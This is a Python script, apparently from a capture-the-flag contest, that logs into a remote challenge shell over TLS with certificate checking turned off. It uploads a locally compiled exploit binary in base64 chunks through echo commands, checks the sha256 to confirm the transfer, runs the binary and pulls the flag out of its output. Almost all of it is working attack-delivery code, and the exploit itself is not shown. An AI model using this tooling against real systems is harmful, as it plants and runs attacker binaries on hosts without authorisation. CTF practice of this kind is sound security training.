#!/usr/bin/env python3
"""
Fast, reliable uploader for the opalfs remote.

Why this works where send.py didn't:
  * build the exploit with musl-gcc -static  (~63 KB instead of ~810 KB)
  * gzip it, then base64 it (~40 KB)
  * append it to the remote as independent `echo -n 'chunk' >> file` commands
    (no heredoc terminator line to be dropped by the serial console)
  * pace each chunk and verify sha256 on the remote, retrying on mismatch

Usage:
  musl-gcc -idirafter /usr/include -idirafter /usr/include/x86_64-linux-gnu \
           -static -O2 -s exploit.c -o exploit
  ./send_fast.py [host] [port] [binary] [remote_path]
"""
import socket, ssl, time, select, re, sys, gzip, base64, hashlib

HOST = sys.argv[1] if len(sys.argv) > 1 else "opalfs-b7721065d6269027.challsc.nitectf.com"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 1337
BIN  = sys.argv[3] if len(sys.argv) > 3 else "exploit"
DEST = sys.argv[4] if len(sys.argv) > 4 else "/tmp/e"

raw = open(BIN, "rb").read()
gz  = gzip.compress(raw, 9)
b64 = base64.b64encode(gz)
EXPECT = hashlib.sha256(raw).hexdigest()

ctx = ssl._create_unverified_context()
s = ctx.wrap_socket(socket.create_connection((HOST, PORT), timeout=30),
                    server_hostname=HOST)
s.settimeout(60)
buf = bytearray()

def drain(seconds):
    end = time.time() + seconds
    while time.time() < end:
        r, _, _ = select.select([s], [], [], 0.2)
        if not r:
            continue
        try:
            d = s.recv(65536)
        except (ssl.SSLWantReadError, BlockingIOError, socket.timeout):
            continue
        if not d:
            return False
        buf.extend(d)
        sys.stdout.buffer.write(d)
        sys.stdout.buffer.flush()
    return True

def wait_for(needle, timeout):
    end = time.time() + timeout
    while time.time() < end:
        if needle in buf:
            return True
        if not drain(0.5):
            return False
    return False

def clean(t):
    return re.sub(r"\x1b\[[0-9;?]*[A-Za-z]", "", t).replace("\r", "")

print("[*] raw=%d gz=%d b64=%d sha256=%s" % (len(raw), len(gz), len(b64), EXPECT))
send = s.sendall
send(b"\n")
if not wait_for(b"$ ", 330):
    print("[!] no shell prompt"); sys.exit(1)
print("[*] shell up")
send(b"stty -echo\n"); drain(0.8)

W = 512
chunks = [b64[i:i + W] for i in range(0, len(b64), W)]

def attempt(pace):
    buf.clear()
    send(b"rm -f /tmp/e.gz.b64\n"); drain(0.4)
    for idx, ch in enumerate(chunks):
        send(b"echo -n '" + ch + b"' >> /tmp/e.gz.b64\n")
        if pace:
            time.sleep(pace)
        if idx % 16 == 15:
            drain(0.05)
    send(b"echo __UP__\n")
    if not wait_for(b"__UP__", 30):
        return None
    buf.clear()
    send(b"base64 -d /tmp/e.gz.b64 > /tmp/e.gz 2>/dev/null; "
         b"gzip -dc /tmp/e.gz > " + DEST.encode() + b" 2>/dev/null; "
         b"sha256sum " + DEST.encode() + b"; echo __SHA__\n")
    if not wait_for(b"__SHA__", 30):
        return None
    m = re.search(r"([0-9a-f]{64})\s", clean(buf.decode("utf-8", "replace")))
    return m.group(1) if m else None

ok = False
for n, pace in enumerate((0.05, 0.1, 0.2)):
    remote = attempt(pace)
    print("[*] attempt %d (pace %.3fs): remote sha=%s" % (n + 1, pace, remote))
    if remote == EXPECT:
        ok = True
        break
if not ok:
    print("[!] upload failed"); sys.exit(1)
print("[+] upload verified (sha256 match)")

buf.clear()
send(b"chmod +x " + DEST.encode() + b"; " + DEST.encode() + b"\n")
end = time.time() + 150
flag = None
while time.time() < end:
    if not drain(0.5):
        break
    m = re.search(r"nite\{[^}]*\}", clean(buf.decode("utf-8", "replace")))
    if m:
        flag = m.group(0)
        drain(2.0)
        break
print("\n=== RESULT ===")
print("[+] FLAG: %s" % flag if flag else "[-] no flag in output")
s.close()
